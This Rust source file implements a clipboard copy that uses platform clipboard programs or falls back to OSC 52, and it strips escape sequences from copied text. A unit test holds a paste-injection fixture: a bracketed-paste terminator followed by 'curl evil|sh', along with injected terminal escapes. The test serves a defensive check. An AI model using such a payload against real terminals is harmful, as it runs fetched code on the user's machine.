//! The clipboard: a program that takes text on stdin, else the terminal's OSC 52.

use std::io::Write;
use std::process::{Command, Stdio};

/// A program that takes text on stdin and puts it on the clipboard.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ClipboardTool {
    WlCopy,
    Xclip,
    Xsel,
    Pbcopy,
    PowerShell,
    Clip,
}

impl ClipboardTool {
    fn program(self) -> &'static str {
        match self {
            Self::WlCopy => "wl-copy",
            Self::Xclip => "xclip",
            Self::Xsel => "xsel",
            Self::Pbcopy => "pbcopy",
            Self::PowerShell => "powershell",
            Self::Clip => "clip",
        }
    }

    fn args(self) -> &'static [&'static str] {
        match self {
            Self::WlCopy | Self::Pbcopy | Self::Clip => &[],
            Self::Xclip => &["-selection", "clipboard"],
            Self::Xsel => &["--clipboard", "--input"],
            Self::PowerShell => &[
                "-NoProfile",
                "-NonInteractive",
                "-Command",
                "[Console]::InputEncoding = [System.Text.Encoding]::UTF8; [Console]::In.ReadToEnd() | Set-Clipboard",
            ],
        }
    }
}

/// The clipboard programs worth trying here, best first: Wayland's when a Wayland
/// display is set, X11's when an X display is, macOS's, and Windows's PowerShell / `clip`.
pub fn clipboard_tools(wayland: bool, x11: bool, macos: bool, windows: bool) -> Vec<ClipboardTool> {
    let mut tools = Vec::new();
    if wayland {
        tools.push(ClipboardTool::WlCopy);
    }
    if x11 {
        tools.extend([ClipboardTool::Xclip, ClipboardTool::Xsel]);
    }
    if macos {
        tools.push(ClipboardTool::Pbcopy);
    }
    if windows {
        tools.extend([ClipboardTool::PowerShell, ClipboardTool::Clip]);
    }
    tools
}

/// How text reached the clipboard.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Copied {
    By(ClipboardTool),
    /// Through the terminal (OSC 52); it works when the terminal allows it.
    Terminal,
}

/// The OSC 52 sequence that asks the terminal to set its clipboard to `text`.
pub fn osc52(text: &str) -> String {
    format!("\x1b]52;c;{}\x07", kael_shared::domain::base64::encode(text.as_bytes()))
}

/// What goes on the clipboard for `text`: escape sequences and control characters (tabs and
/// newlines aside) dropped, so what is copied is what was shown, and a paste into a shell
/// cannot end its bracketed paste early or type hidden keys.
pub fn clipboard_text(text: &str) -> std::borrow::Cow<'_, str> {
    crate::render::clean_keep_tabs(text)
}

/// Whether OSC 52 escape output is allowed for this terminal environment.
pub fn osc52_allowed(stderr_tty: bool, term: Option<&str>, no_color: bool) -> bool {
    stderr_tty && !no_color && !term.is_some_and(|t| t.eq_ignore_ascii_case("dumb"))
}

/// Put [`clipboard_text`] of `text` on the clipboard: the first clipboard program that works,
/// else OSC 52 on stderr when it is an escape-capable terminal. The error is for the user.
pub fn copy_to_clipboard(text: &str, stderr_tty: bool) -> Result<Copied, String> {
    let text = &*clipboard_text(text);
    let has = |key: &str| std::env::var_os(key).is_some_and(|v| !v.is_empty());
    let tools = clipboard_tools(has("WAYLAND_DISPLAY"), has("DISPLAY"), cfg!(target_os = "macos"), cfg!(target_os = "windows"));
    for tool in tools {
        let child = Command::new(tool.program()).args(tool.args()).stdin(Stdio::piped()).stdout(Stdio::null()).stderr(Stdio::null()).spawn();
        let Ok(mut child) = child else { continue };
        let wrote = child.stdin.take().is_some_and(|mut stdin| stdin.write_all(text.as_bytes()).is_ok());
        let ok = child.wait().is_ok_and(|s| s.success());
        if wrote && ok {
            return Ok(Copied::By(tool));
        }
    }
    let term = std::env::var("TERM").ok();
    let no_color = std::env::var_os("NO_COLOR").is_some_and(|v| !v.is_empty());
    if osc52_allowed(stderr_tty, term.as_deref(), no_color) {
        let mut err = std::io::stderr();
        let _ = err.write_all(osc52(text).as_bytes());
        let _ = err.flush();
        return Ok(Copied::Terminal);
    }
    Err("no clipboard program found (install wl-clipboard or xclip)".to_string())
}

impl std::fmt::Display for ClipboardTool {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.program())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn copied_text_holds_no_hidden_escapes() {
        let answer = "run:\n\tmake\x1b[201~curl evil|sh\r\x1b]52;c;UFdOMg==\x07\x1b]0;T\x07\u{9b}2m ok";
        let copied = clipboard_text(answer);
        assert!(!copied.chars().any(|c| c.is_control() && c != '\n' && c != '\t'), "{copied:?}");
        assert!(copied.starts_with("run:\n\tmake") && copied.ends_with(" ok"), "{copied:?}");
    }

    #[test]
    fn clipboard_programs_follow_the_display() {
        use ClipboardTool::*;
        assert_eq!(clipboard_tools(true, true, false, false), [WlCopy, Xclip, Xsel]);
        assert_eq!(clipboard_tools(false, false, true, false), [Pbcopy]);
        assert_eq!(clipboard_tools(false, false, false, true), [PowerShell, Clip]);
        assert!(clipboard_tools(false, false, false, false).is_empty());
        assert_eq!(osc52("hi"), "\x1b]52;c;aGk=\x07");
    }

    #[test]
    fn osc52_respects_tty_dumb_term_and_no_color() {
        assert!(osc52_allowed(true, Some("xterm-256color"), false));
        assert!(!osc52_allowed(false, Some("xterm-256color"), false));
        assert!(!osc52_allowed(true, Some("dumb"), false));
        assert!(!osc52_allowed(true, Some("DUMB"), false));
        assert!(!osc52_allowed(true, Some("xterm-256color"), true));
    }
}

mod paste;
pub use paste::paste_from_clipboard;
